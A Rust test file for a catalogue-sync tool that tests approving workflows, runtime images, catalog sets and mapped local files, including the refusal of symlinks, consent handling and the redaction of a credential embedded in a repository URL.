    a.write(&format!("{component}/files/README.md"), "x");
    let link = format!("{component}/files/key");
    symlink(root.0.join("private"), a.folder.join(&link)).unwrap();

    let overview = a.overview().await;
    let left_out: Vec<_> = overview
        .left_out
        .iter()
        .map(|out| out.path.as_str())
        .collect();
    assert_eq!(left_out, [".git", "workflows/wf.yaml.example"]);
    let proposal = overview.proposal.unwrap();
    assert_eq!(proposal.problems[0].file.as_str(), link);
    assert!(proposal.problems[0]
        .reason
        .as_str()
        .contains("symbolic link"));
    assert_eq!(proposal.unused_components[0].as_str(), "notes");
    refused(
        a.client
            .approve(&proposal.id, &Selection::default(), &[])
            .await,
    );
    assert!(instance
        .api
        .catalogue_status()
        .await
        .unwrap()
        .active
        .is_none());

    fs::remove_file(a.folder.join(&link)).unwrap();
    a.approve_all().await;
    let sent = instance.active().await.content.files;
    assert!(sent.contains_key(&format!("{component}/files/README.md")));
    assert!(!sent.contains_key(".git/config"));
}

#[tokio::test]
async fn the_controller_decides_whether_images_are_needed() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let a = Computer::new(&root.0, "a", instance.clone());
    a.write("runtime/runtime-runner.yaml", "base: debian:trixie-slim\n");

    instance.set_target(None);
    let proposal = a.proposal(&Selection::default()).await;
    assert!(proposal.blockers[0].as_str().contains("no controller"));

    // Process mode needs no engine.
    instance.set_target(Some(ImageCapability::None));
    a.approve_all().await;
    assert_eq!(a.builds(), 0);
    assert!(instance.active().await.content.images.is_empty());

    // Docker after it: the folder is the same, the image is missing.
    instance.set_target(Some(docker()));
    let proposal = a.proposal(&Selection::default()).await;
    assert!(proposal.has_changes && items(&proposal).is_empty());
    assert!(proposal.images[0].build.is_some());
    a.approve_all().await;
    assert_eq!(a.builds(), 1);
    let images = instance.active().await.content.images;
    assert!(images.contains_key(&RuntimeKind::Runner.into()));
    let output = a.client.job().unwrap().output;
    assert_eq!(output[0].as_str(), "<U+001B>[1mStep 1<U+001B>[0m");

    // New upstream versions are an item of their own, which can be skipped.
    a.client.check(Prompts::Never).await.unwrap();
    let news = a.proposal(&Selection::default()).await;
    assert!(news.has_changes && news.upstream[0].is_selected);
    let choice = without(news.upstream[0].choice.clone());
    assert!(!a.proposal(&choice).await.has_changes);
    let skip = |seen: ProposalId| {
        let (client, all) = (a.client.clone(), Selection::default());
        async move {
            client
                .skip_upstream(&seen, &all, &[RuntimeKind::Runner.into()])
                .await
        }
    };
    // The proposal without the new versions is not the one that shows them.
    let other = a.proposal(&choice).await.id;
    assert_eq!(skip(other).await, Err(Error::Changed));
    skip(news.id).await.unwrap();
    assert!(!a.proposal(&Selection::default()).await.has_changes);
}

#[tokio::test]
async fn a_finished_version_is_sent_later_as_it_was_approved_and_a_cancelled_one_is_not_kept() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let a = Computer::new(&root.0, "a", instance.clone());
    a.write("runtime/runtime-runner.yaml", "base: debian:trixie-slim\n");
    a.write("workflows/wf.yaml", &workflow("wf", 1));
    let all = Selection::default();

    *a.engine.waits_for_cancel.lock().unwrap() = true;
    let proposal = a.proposal(&all).await;
    a.client.approve(&proposal.id, &all, &[]).await.unwrap();
    let second = a.client.approve(&proposal.id, &all, &[]).await;
    assert_eq!(second, Err(Error::Busy));
    a.client.shutdown().await;
    assert_eq!(a.client.wait_job().await, Some(JobResult::Cancelled));
    assert!(a.overview().await.unsent.is_none());
    *a.engine.waits_for_cancel.lock().unwrap() = false;

    // The send fails. Another start of the client offers the version.
    *instance.next_write.lock().unwrap() = Write::IsNotReceived;
    let failed = a.approve(&all).await;
    assert!(matches!(failed, JobResult::Failed { is_kept: true, .. }));
    a.write("workflows/wf.yaml", &workflow("wf", 2));
    let a = Computer::new(&root.0, "a", instance.clone());
    let unsent = a.overview().await.unsent.unwrap();
    assert!(unsent.refusal.is_none() && unsent.folder_differs);
    // Only the version that the owner saw is sent or forgotten.
    let other = unsent.built_at + chrono::TimeDelta::seconds(1);
    assert_eq!(a.client.send_unsent(other).await, Err(Error::Changed));
    assert_eq!(a.client.discard_unsent(other).await, Err(Error::Changed));
    a.client.send_unsent(unsent.built_at).await.unwrap();
    let sent = a.client.wait_job().await.unwrap();
    assert!(matches!(sent, JobResult::Approved { .. }), "{sent:?}");
    assert_eq!(a.builds(), 0, "no second build");
    let files = instance.active().await.content.files;
    let approved = sha256_hex(workflow("wf", 1).as_bytes());
    assert_eq!(files["workflows/wf.yaml"].sha256, approved);

    // Only the answer is lost: the version is active and the folder in step.
    *instance.next_write.lock().unwrap() = Write::AnswerIsLost;
    let lost = a.approve(&all).await;
    assert!(matches!(lost, JobResult::Failed { is_kept: true, .. }));
    let overview = a.overview().await;
    assert!(overview.unsent.is_none());
    assert_eq!(overview.base, BaseView::Current { number: 2 });
    assert!(!overview.proposal.unwrap().has_changes);
}

#[tokio::test]
async fn a_finished_version_that_no_longer_fits_the_instance_is_not_sent() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let a = Computer::new(&root.0, "a", instance.clone());
    a.write("runtime/runtime-runner.yaml", "base: debian:trixie-slim\n");
    a.write("workflows/wf.yaml", &workflow("wf", 1));
    *instance.next_write.lock().unwrap() = Write::IsNotReceived;
    let failed = a.approve(&Selection::default()).await;
    assert!(matches!(failed, JobResult::Failed { is_kept: true, .. }));
    let is_refused = |reason: &'static str| {
        let a = &a;
        async move {
            let unsent = a.overview().await.unsent.unwrap();
            let shown = unsent.refusal.expect(reason);
            assert!(shown.as_str().contains(reason), "{shown:?}");
            let sent = refused(a.client.send_unsent(unsent.built_at).await);
            assert!(sent.contains(reason), "{sent}");
        }
    };

    let mut other_daemon = docker();
    if let ImageCapability::Docker { daemon_id, .. } = &mut other_daemon {
        *daemon_id = "other".to_string();
    }
    instance.set_target(Some(other_daemon));
    is_refused("cannot run its images").await;
    instance.set_target(Some(docker()));
    assert!(a.overview().await.unsent.unwrap().refusal.is_none());

    let b = Computer::new(&root.0, "b", instance.clone());
    b.write("workflows/other.yaml", &workflow("other", 1));
    assert_eq!(b.approve_all().await, 1);
    is_refused("version 1 is active now").await;
}

#[tokio::test]
async fn a_known_instance_with_a_new_address_is_not_used_before_the_owner_accepts_it() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let old = Computer::new(&root.0, "a", instance.clone());
    old.write("workflows/wf.yaml", &workflow("wf", 1));
    old.approve_all().await;

    let new = Computer::at(&root.0, "a", "https://new.example.com", instance, None);
    let overview = new.overview().await;
    let addresses = overview.new_address.unwrap();
    assert_eq!(addresses.known.as_str(), "https://narsor.example.com");
    assert_eq!(addresses.now.as_str(), "https://new.example.com");
    assert!(overview.proposal.is_none());
    let always = Some(std::time::Duration::ZERO);
    assert_eq!(new.client.check_if_due(always).await, Ok(None));
    let merge = new.client.merge().await;
    assert!(matches!(merge, Err(Error::NewAddress { .. })));

    let older = NewAddress {
        known: addresses.now.clone(),
        ..addresses.clone()
    };
    let refused = new.client.accept_address(&older).await;
    assert_eq!(refused, Err(Error::Changed));
    new.client.accept_address(&addresses).await.unwrap();
    assert_eq!(new.overview().await.base, BaseView::Current { number: 1 });
    assert!(new.client.check_if_due(always).await.unwrap().is_some());
    let day = Some(std::time::Duration::from_secs(24 * 3600));
    assert_eq!(new.client.check_if_due(day).await, Ok(None));
}

/// The set `team` gets the component `claude-home` with the text `component`
/// of its `component.yaml`, and the owner's runtime of tasks names it.
pub(crate) fn add_claude_home(repository: &SetRepository, computer: &Computer, component: &str) {
    write(
        &repository.dir,
        "narsor-set.yaml",
        "name: Team tools\nworkflows: [flows/review.yaml]\n\
         components: [components/lint, components/claude-home]\n",
    );
    write(
        &repository.dir,
        "components/claude-home/component.yaml",
        component,
    );
    repository.commit();
    computer.write(
        "runtime/runtime-runner.yaml",
        "base: debian:trixie-slim\ncomponents: [tool, team/lint, team/claude-home]\n",
    );
}

/// The registration of `team` with the local files `mapped` of `claude-home`,
/// as `slot: path` lines.
pub(crate) fn map_local_files(computer: &Computer, mapped: &[(&str, &str)]) {
    let lines: String = mapped
        .iter()
        .map(|(slot, path)| format!("          {slot}: {path}\n"))
        .collect();
    computer.write(
        "catalog-sets.yaml",
        &format!(
            "sets:\n  team:\n    url: {SET_URL}\n    file: narsor-set.yaml\n    \
             local_files:\n      claude-home:\n{lines}"
        ),
    );
}

const AGENTS: &str = "sets/team/components/claude-home/files/.claude/AGENTS.md";

fn local_file_states(proposal: &Proposal) -> Vec<(&str, Option<&str>, &str)> {
    proposal
        .local_files
        .iter()
        .map(|view| {
            let path = view.local_path.as_ref().map(|path| path.as_str());
            (view.slot.as_str(), path, view.state.text())
        })
        .collect()
}

#[tokio::test]
async fn a_mapped_local_file_is_approved_with_the_set_and_its_change_builds_no_image() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let repository = SetRepository::new(&root.0);
    let a = Computer::at(
        &root.0,
        "a",
        "x",
        instance.clone(),
        Some(repository.clone()),
    );
    a.upstream_has_nothing_new();
    fill_with_set(&a);
    add_claude_home(
        &repository,
        &a,
        "install: { inline: 'true' }\nlocal_files: [{ name: agents, to: .claude/AGENTS.md }]\n",
    );
    map_local_files(&a, &[("agents", "~/.claude/AGENTS.md")]);
    write(&a.home, ".claude/AGENTS.md", "# first\n");
    fetch_set(&a).await;

    let first = a.proposal(&Selection::default()).await;
    assert_eq!(
        local_file_states(&first),
        [("agents", Some("~/.claude/AGENTS.md"), "mapped")]
    );
    a.approve_all().await;
    let approved = instance.active().await.content.files;
    assert_eq!(approved[AGENTS].sha256, sha256_hex(b"# first\n"));
    let builds = a.builds();

    write(&a.home, ".claude/AGENTS.md", "# second\n");
    let changed = a.proposal(&Selection::default()).await;
    let of_team = changed
        .sources
        .iter()
        .find(|source| source.choice == team())
        .unwrap();
    let names: Vec<_> = of_team
        .items
        .iter()
        .map(|item| item.item.as_str())
        .collect();
    assert_eq!(names, ["component/team/claude-home"]);
    assert!(changed.images.iter().all(|image| image.build.is_none()));
    let waiting: Vec<_> = changed
        .waiting
        .iter()
        .map(|item| item.item.as_str())
        .collect();
    assert_eq!(waiting, Vec::<&str>::new(), "a local file is not a script");
    a.approve_all().await;
    assert_eq!(a.builds(), builds);
    let second = instance.active().await.content.files;
    assert_eq!(second[AGENTS].sha256, sha256_hex(b"# second\n"));

    // A set that is left out keeps the local files it was approved with.
    write(&a.home, ".claude/AGENTS.md", "# third\n");
    a.write("workflows/build.yaml", &workflow("build", 2));
    let result = a.approve(&without(team())).await;
    assert!(matches!(result, JobResult::Approved { .. }), "{result:?}");
    let third = instance.active().await.content.files;
    assert_eq!(third[AGENTS], second[AGENTS]);
    assert_ne!(
        third["workflows/build.yaml"],
        second["workflows/build.yaml"]
    );
}

#[tokio::test]
async fn a_required_slot_without_a_local_file_blocks_and_an_optional_one_does_not() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let repository = SetRepository::new(&root.0);
    let a = Computer::at(
        &root.0,
        "a",
        "x",
        instance.clone(),
        Some(repository.clone()),
    );
    a.upstream_has_nothing_new();
    fill_with_set(&a);
    add_claude_home(
        &repository,
        &a,
        "local_files: [{ name: agents, to: .claude/AGENTS.md }]\n",
    );
    map_local_files(&a, &[("agnets", "~/.claude/AGENTS.md")]);
    fetch_set(&a).await;

    let required = a.proposal(&Selection::default()).await;
    assert_eq!(local_file_states(&required), [("agents", None, "missing")]);
    let reasons: Vec<_> = required
        .problems
        .iter()
        .map(|p| p.reason.as_str())
        .collect();
    assert!(
        reasons
            .iter()
            .any(|reason| ["'team'", "'claude-home'", "'agents'"]
                .iter()
                .all(|part| reason.contains(part))
                && reason.contains("sets.team.local_files.claude-home.agents")),
        "{reasons:?}"
    );
    assert!(required
        .blockers
        .iter()
        .any(|blocker| blocker.as_str().contains("not valid")));
    let warnings: Vec<_> = required
        .local_file_warnings
        .iter()
        .map(|w| w.as_str())
        .collect();
    assert!(
        warnings.len() == 1 && warnings[0].contains("sets.team.local_files.claude-home.agnets"),
        "{warnings:?}"
    );

    // Optional: a missing local path leaves the slot empty. Another computer,
    // which does not have the file, takes it out of the approved version.
    write(
        &repository.dir,
        "components/claude-home/component.yaml",
        "local_files: [{ name: agents, to: .claude/AGENTS.md, optional: true }]\n",
    );
    repository.commit();
    a.client.check(Prompts::Never).await.unwrap();
    map_local_files(&a, &[("agents", "~/.claude/AGENTS.md")]);
    write(&a.home, ".claude/AGENTS.md", "# mine\n");
    a.approve_all().await;
    assert!(instance.active().await.content.files.contains_key(AGENTS));
    let b = Computer::new(&root.0, "b", instance.clone());
    b.client.download().await.unwrap();

    let optional = b.proposal(&Selection::default()).await;

    assert_eq!(
        local_file_states(&optional),
        [("agents", Some("~/.claude/AGENTS.md"), "unmapped (optional)")]
    );
    assert_eq!(item_names(&optional), ["component/team/claude-home"]);
    assert_eq!(optional.blockers, []);
    b.approve_all().await;
    assert!(!instance.active().await.content.files.contains_key(AGENTS));
}

#[tokio::test]
async fn a_slot_over_a_file_of_the_set_or_with_a_link_out_of_its_directory_is_a_problem() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let repository = SetRepository::new(&root.0);
    let a = Computer::at(
        &root.0,
        "a",
        "x",
        instance.clone(),
        Some(repository.clone()),
    );
    fill_with_set(&a);
    write(
        &repository.dir,
        "components/claude-home/files/.claude/AGENTS.md",
        "git\n",
    );
    add_claude_home(
        &repository,
        &a,
        "local_files: [{ name: claude, to: .claude }]\n",
    );
    write(&a.home, "claude/ok.md", "ok\n");
    symlink(
        root.0.join("set/narsor-set.yaml"),
        a.home.join("claude/out"),
    )
    .unwrap();
    map_local_files(&a, &[("claude", "~/claude")]);
    fetch_set(&a).await;

    let proposal = a.proposal(&Selection::default()).await;

    assert_eq!(
        local_file_states(&proposal),
        [("claude", Some("~/claude"), "problem")]
    );
    let reasons: Vec<_> = proposal
        .problems
        .iter()
        .map(|p| p.reason.as_str())
        .collect();
    assert!(
        reasons.iter().any(|reason| reason.contains("overlaps")),
        "{reasons:?}"
    );
    fs::remove_file(
        repository
            .dir
            .join("components/claude-home/files/.claude/AGENTS.md"),
    )
    .unwrap();
    repository.commit();
    a.client.check(Prompts::Never).await.unwrap();
    let linked = a.proposal(&Selection::default()).await;
    let reasons: Vec<_> = linked.problems.iter().map(|p| p.reason.as_str()).collect();
    assert!(
        reasons.iter().any(|reason| reason.contains("'out'")),
        "{reasons:?}"
    );
}

#[tokio::test]
async fn a_set_file_above_a_slot_target_is_a_problem_of_the_slot_not_a_failed_proposal() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let repository = SetRepository::new(&root.0);
    let a = Computer::at(&root.0, "a", "x", instance, Some(repository.clone()));
    fill_with_set(&a);
    write(
        &repository.dir,
        "components/claude-home/files/.claude",
        "git\n",
    );
    add_claude_home(
        &repository,
        &a,
        "local_files: [{ name: agents, to: .claude/AGENTS.md }]\n",
    );
    write(&a.home, ".claude/AGENTS.md", "# mine\n");
    map_local_files(&a, &[("agents", "~/.claude/AGENTS.md")]);
    fetch_set(&a).await;

    let proposal = a.proposal(&Selection::default()).await;

    assert_eq!(
        local_file_states(&proposal),
        [("agents", Some("~/.claude/AGENTS.md"), "problem")]
    );
    let reasons: Vec<_> = proposal
        .problems
        .iter()
        .map(|p| p.reason.as_str())
        .collect();
    assert!(
        reasons.iter().any(|reason| reason.contains("overlaps")),
        "{reasons:?}"
    );
}

#[tokio::test]
async fn an_older_fetched_copy_does_not_refuse_a_slot_of_a_newer_approved_commit() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let repository = SetRepository::new(&root.0);
    let computer = |name| {
        Computer::at(
            &root.0,
            name,
            "x",
            instance.clone(),
            Some(repository.clone()),
        )
    };
    let a = computer("a");
    a.upstream_has_nothing_new();
    fill_with_set(&a);
    write(
        &repository.dir,
        "components/claude-home/files/.claude/AGENTS.md",
        "git\n",
    );
    add_claude_home(&repository, &a, "start: { inline: 'true' }\n");
    fetch_set(&a).await;
    a.approve_all().await;
    // The set moves its file into a slot, and another computer approves that.
    fs::remove_file(
        repository
            .dir
            .join("components/claude-home/files/.claude/AGENTS.md"),
    )
    .unwrap();
    write(
        &repository.dir,
        "components/claude-home/component.yaml",
        "local_files: [{ name: agents, to: .claude/AGENTS.md }]\n",
    );
    repository.commit();
    let b = computer("b");
    b.upstream_has_nothing_new();
    b.client.download().await.unwrap();
    map_local_files(&b, &[("agents", "~/.claude/AGENTS.md")]);
    write(&b.home, ".claude/AGENTS.md", "# b\n");
    fetch_set(&b).await;
    b.approve_all().await;
    a.client.merge().await.unwrap();
    write(&a.home, ".claude/AGENTS.md", "# a\n");

    let proposal = a.proposal(&Selection::default()).await;

    assert_eq!(
        local_file_states(&proposal),
        [("agents", Some("~/.claude/AGENTS.md"), "mapped")],
        "{:?}",
        proposal.problems
    );
}

// ---------------------------------------------------------------------
// One source at a time: its check, its state and its approval
// ---------------------------------------------------------------------

/// `catalog-sets.yaml` with one registration of the test repository for
/// each prefix, in this order.
fn registrations_of(prefixes: &[&str]) -> String {
    let mut text = "sets:\n".to_string();
    for prefix in prefixes {
        text.push_str(&format!(
            "  {prefix}:\n    url: {SET_URL}\n    file: narsor-set.yaml\n"
        ));
    }
    text
}

/// A computer whose folder registers `prefixes`, with an own workflow and
/// the runtime of tasks with an own component.
fn computer_with_sets(
    root: &TempDir,
    instance: Arc<Instance>,
    prefixes: &[&str],
) -> (Arc<SetRepository>, Computer) {
    let repository = SetRepository::new(&root.0);
    let a = Computer::at(&root.0, "a", "x", instance, Some(repository.clone()));
    a.write("workflows/build.yaml", &workflow("build", 1));
    a.write("catalog-sets.yaml", &registrations_of(prefixes));
    // The first set's component is in the runtime, so its scripts need a
    // consent.
    a.write(
        "runtime/runtime-runner.yaml",
        &format!(
            "base: debian:trixie-slim\ncomponents: [tool, {}/lint]\n",
            prefixes[0]
        ),
    );
    a.write(
        "runtime/components/tool/component.yaml",
        "install: install.sh\nversion: version.sh\n",
    );
    a.write("runtime/components/tool/install.sh", "install tool\n");
    a.write("runtime/components/tool/version.sh", "echo 1\n");
    (repository, a)
}

/// [`computer_with_sets`] whose sets are fetched and approved.
async fn approved_sets(
    root: &TempDir,
    prefixes: &[&str],
) -> (Arc<Instance>, Arc<SetRepository>, Computer) {
    let instance = Instance::start(root.0.join("server")).await;
    let (repository, a) = computer_with_sets(root, instance.clone(), prefixes);
    fetch_set(&a).await;
    a.approve_all().await;
    (instance, repository, a)
}

fn source<'a>(overview: &'a Overview, choice: &Choice) -> &'a SourceView {
    let sources = overview.sources.iter();
    sources
        .clone()
        .find(|source| source.choice == *choice)
        .unwrap_or_else(|| {
            panic!(
                "no row {choice}: {:?}",
                sources.map(|s| &s.choice).collect::<Vec<_>>()
            )
        })
}

fn set(prefix: &str) -> Choice {
    Choice::Set(prefix.to_string())
}

fn checked_at(overview: &Overview, choice: &Choice) -> chrono::DateTime<chrono::Utc> {
    let check = source(overview, choice).last_check.as_ref();
    check.expect("a last check").at
}

#[tokio::test]
async fn a_check_of_one_set_fetches_only_that_set_and_moves_only_its_time() {
    let root = TempDir::new();
    let (_instance, repository, a) = approved_sets(&root, &["set-a", "set-b"]).await;
    let before = a.overview().await;
    let (fetched, checks) = (repository.fetched_sets().len(), a.checks());

    let checked = a
        .client
        .check_scope(CheckScope::Set("set-b".to_string()), Prompts::Never)
        .await
        .unwrap();

    assert_eq!(checked.problems, []);
    assert_eq!(repository.fetched_sets()[fetched..], ["set-b"]);
    assert_eq!(a.checks(), checks, "no version of a tool is read");
    let after = a.overview().await;
    assert!(checked_at(&after, &set("set-b")) > checked_at(&before, &set("set-b")));
    assert_eq!(
        checked_at(&after, &set("set-a")),
        checked_at(&before, &set("set-a"))
    );
    assert_eq!(
        checked_at(&after, &Choice::Own),
        checked_at(&before, &Choice::Own)
    );
    assert_eq!(after.last_check, before.last_check, "the whole check stays");
}

#[tokio::test]
async fn a_check_of_the_own_catalogue_reads_tool_versions_and_fetches_no_set() {
    let root = TempDir::new();
    let (_instance, repository, a) = approved_sets(&root, &["set-a", "set-b"]).await;
    let before = a.overview().await;
    let (fetches, checks) = (repository.fetches(), a.checks());

    a.client
        .check_scope(CheckScope::Own, Prompts::Never)
        .await
        .unwrap();

    assert_eq!(repository.fetches(), fetches);
    assert_eq!(a.checks(), checks + 1);
    let after = a.overview().await;
    assert!(checked_at(&after, &Choice::Own) > checked_at(&before, &Choice::Own));
    for prefix in ["set-a", "set-b"] {
        assert_eq!(
            checked_at(&after, &set(prefix)),
            checked_at(&before, &set(prefix))
        );
    }
}

#[tokio::test]
async fn a_whole_check_records_every_source_and_keeps_the_old_record() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let (_repository, a) = computer_with_sets(&root, instance, &["set-a", "set-b"]);
    // Another ref is another consent, which the owner does not give.
    let text = format!("{}    ref: other\n", registrations_of(&["set-a", "set-b"]));
    a.write("catalog-sets.yaml", &text);
    let proposal = a.proposal(&Selection::default()).await;
    let set_a: Vec<ConsentId> = proposal
        .waiting
        .iter()
        .filter(|waiting| waiting.item.as_str() == "set-a")
        .map(|waiting| waiting.id.clone())
        .collect();
    a.client.agree(&Selection::default(), &set_a).await.unwrap();

    a.client.check(Prompts::Never).await.unwrap();

    let overview = a.overview().await;
    let waits = "the catalog set 'set-b' was not fetched: its registration waits for your consent";
    let whole = overview.last_check.as_ref().unwrap();
    assert_eq!(
        whole
            .problems
            .iter()
            .map(|p| p.as_str())
            .collect::<Vec<_>>(),
        [waits]
    );
    let problems = |choice: &Choice| {
        let check = source(&overview, choice).last_check.clone().unwrap();
        assert_eq!(check.at, whole.at);
        check
            .problems
            .iter()
            .map(|p| p.to_string())
            .collect::<Vec<_>>()
    };
    assert_eq!(problems(&set("set-b")), [waits]);
    assert_eq!(problems(&set("set-a")), Vec::<String>::new());
    assert_eq!(problems(&Choice::Own), Vec::<String>::new());
}

#[tokio::test]
async fn a_check_of_an_unregistered_set_is_refused() {
    let root = TempDir::new();
    let (_instance, repository, a) = approved_sets(&root, &["set-a"]).await;
    let fetches = repository.fetches();

    let refusal = refused(
        a.client
            .check_scope(CheckScope::Set("gone".to_string()), Prompts::Never)
            .await,
    );

    assert!(refusal.contains("'gone'"), "{refusal}");
    assert_eq!(repository.fetches(), fetches);
}

#[tokio::test]
async fn a_set_with_a_new_commit_and_a_missing_consent_needs_attention() {
    let root = TempDir::new();
    let (_instance, repository, a) = approved_sets(&root, &["set-a"]).await;
    // A new script of the set's component waits for the owner's consent.
    write(&repository.dir, "components/lint/version.sh", "echo 2\n");
    repository.commit();

    a.client.check(Prompts::Never).await.unwrap();

    let overview = a.overview().await;
    let row = source(&overview, &set("set-a"));
    assert!(row.commit.is_some(), "a new commit");
    assert!(!row.consents.is_empty(), "a missing consent");
    assert_eq!(row.mark, SourceMark::NeedsAttention);
    assert_eq!(source(&overview, &Choice::Own).mark, SourceMark::UpToDate);
}

#[tokio::test]
async fn the_sets_panel_lists_local_then_the_file_order_then_removed_sets() {
    let root = TempDir::new();
    let (_instance, _repository, a) = approved_sets(&root, &["set-a", "set-c"]).await;
    a.write("catalog-sets.yaml", &registrations_of(&["set-b", "set-a"]));

    let overview = a.overview().await;

    let rows: Vec<String> = overview
        .sources
        .iter()
        .map(|row| row.choice.to_string())
        .collect();
    assert_eq!(rows, ["own", "set-b", "set-a", "set-c"]);
    let removed = source(&overview, &set("set-c"));
    assert!(!removed.is_registered);
    assert_eq!(removed.mark, SourceMark::NewVersion);
    assert_eq!(
        source(&overview, &set("set-b")).mark,
        SourceMark::NeedsAttention,
        "never fetched"
    );
}

#[tokio::test]
async fn a_problem_in_catalog_sets_yaml_marks_each_set_as_needing_attention_not_removed() {
    let bad_entry = format!(
        "{}  set-b:\n    url: {SET_URL}\n    file: ../outside.yaml\n",
        registrations_of(&["set-a"])
    );
    for (case, text) in [
        ("a parse error", "sets: [\n".to_string()),
        ("a bad entry", bad_entry),
    ] {
        let root = TempDir::new();
        let (_instance, _repository, a) = approved_sets(&root, &["set-a"]).await;
        a.write("catalog-sets.yaml", &text);

        let overview = a.overview().await;

        let row = source(&overview, &set("set-a"));
        assert!(row.is_registered, "{case}");
        assert_eq!(row.mark, SourceMark::NeedsAttention, "{case}");
        assert!(row.items.is_empty(), "{case}: {:?}", row.items);
        assert!(
            row.problems[0].as_str().starts_with("catalog-sets.yaml"),
            "{case}"
        );
    }
}

#[tokio::test]
async fn without_a_folder_an_approved_set_is_not_shown_as_removed() {
    let root = TempDir::new();
    let (instance, _repository, _a) = approved_sets(&root, &["set-a"]).await;
    let b = Computer::new(&root.0, "b", instance.clone());

    let overview = b.overview().await;

    assert!(!overview.has_folder);
    assert!(source(&overview, &set("set-a")).is_registered);
}

#[tokio::test]
async fn a_left_out_source_still_shows_its_changes() {
    let root = TempDir::new();
    let (_instance, _repository, a) = approved_sets(&root, &["set-a"]).await;
    a.write("workflows/build.yaml", &workflow("build", 2));

    let overview = a.client.refresh(&without(Choice::Own)).await.unwrap();

    let own = source(&overview, &Choice::Own);
    let items: Vec<&str> = own.items.iter().map(|item| item.item.as_str()).collect();
    assert_eq!(items, ["workflow/build"]);
    assert_eq!(own.mark, SourceMark::NewVersion);
}

#[tokio::test]
async fn the_details_of_a_set_name_its_credentials_and_never_a_value() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let a = Computer::new(&root.0, "a", instance);
    a.write("workflows/build.yaml", &workflow("build", 1));
    a.write(
        "catalog-sets.yaml",
        "sets:\n  team:\n    url: https://bot:hunter2@git.example.com/team/catalog.git\n    \
         ref: main\n    file: narsor-set.yaml\n    secret: fetch-token\n    \
         credentials: [deploy-key]\n",
    );

    let overview = a.overview().await;

    let SourceConfig::Set(config) = &source(&overview, &team()).config else {
        panic!("the configuration of a set");
    };
    assert_eq!(
        config.repository.as_str(),
        "https://git.example.com/team/catalog.git"
    );
    assert_eq!(config.git_ref.as_ref().map(|r| r.as_str()), Some("main"));
    assert_eq!(
        config.secret.as_ref().map(|s| s.as_str()),
        Some("fetch-token")
    );
    assert_eq!(config.credentials[0].as_str(), "deploy-key");
    let json = serde_json::to_string(&overview.sources).unwrap();
    assert!(!json.contains("hunter2"), "{json}");
}

#[tokio::test]
async fn a_conflict_marks_only_the_own_catalogue() {
    let root = TempDir::new();
    let instance = Instance::start(root.0.join("server")).await;
    let a = Computer::new(&root.0, "a", instance.clone());
    let b = Computer::new(&root.0, "b", instance.clone());
    a.write("workflows/both.yaml", &workflow("both", 1));
    a.approve_all().await;
    b.client.download().await.unwrap();
    a.write("workflows/both.yaml", &workflow("both", 2));
    a.approve_all().await;
    b.write("workflows/both.yaml", &workflow("both", 3));
    b.client.merge().await.unwrap();

    let overview = b.overview().await;

    let own = source(&overview, &Choice::Own);
    assert_eq!(own.mark, SourceMark::Conflict);
    assert_eq!(own.conflicts[0].as_str(), "workflow/both");
}

#[tokio::test]
async fn approving_one_source_keeps_the_others_as_approved() {
    let root = TempDir::new();
    let (instance, repository, a) = approved_sets(&root, &["set-a"]).await;
    let before = instance.active().await.content;
    a.write("workflows/build.yaml", &workflow("build", 2));
    write(&repository.dir, "flows/review.yaml", &workflow("review", 2));
    repository.commit();
    a.client.check(Prompts::Never).await.unwrap();

    let result = a.approve(&Selection::only(&set("set-a"))).await;

    assert!(matches!(result, JobResult::Approved { .. }), "{result:?}");
    let after = instance.active().await.content;
    let build = "workflows/build.yaml";
    assert_eq!(
        after.files[build], before.files[build],
        "the own item stays"
    );
    let review = "sets/set-a/workflows/review.yaml";
    assert_ne!(
        after.files.get(review),
        before.files.get(review),
        "the set's change is in"
    );
}
